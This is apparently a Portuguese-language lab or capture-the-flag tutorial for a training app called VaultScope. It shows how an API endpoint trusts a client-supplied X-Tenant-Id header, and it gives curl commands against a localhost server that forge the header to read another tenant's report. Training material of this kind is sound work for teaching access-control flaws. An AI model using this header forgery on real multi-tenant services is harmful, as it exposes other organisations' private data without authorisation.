# Tutorial — Nível 1: Fronteira de Organização (VaultScope)

A API `/api/reports/<id>` seleciona o tenant a partir do cabeçalho HTTP `X-Tenant-Id` sem confrontá-lo com a identidade da sessão.

## Fluxo de Resolução

```mermaid
flowchart LR
    A[GET /api/reports/101 como acme] --> B[Acesso normal sem flag]
    B --> C[GET /api/reports/900 como acme]
    C --> D[404 Not Found]
    D --> E[Trocar X-Tenant-Id para audit-core]
    E --> F[Capturar audit_receipt.txt]
```

## Passo a Passo

1. Teste o acesso normal do tenant `acme`:

```sh
curl -s http://127.0.0.1:8093/api/reports/101
curl -i http://127.0.0.1:8093/api/reports/900
```

2. Forje o cabeçalho `X-Tenant-Id: audit-core`:

```sh
curl -s -H "X-Tenant-Id: audit-core" http://127.0.0.1:8093/api/reports/900
```
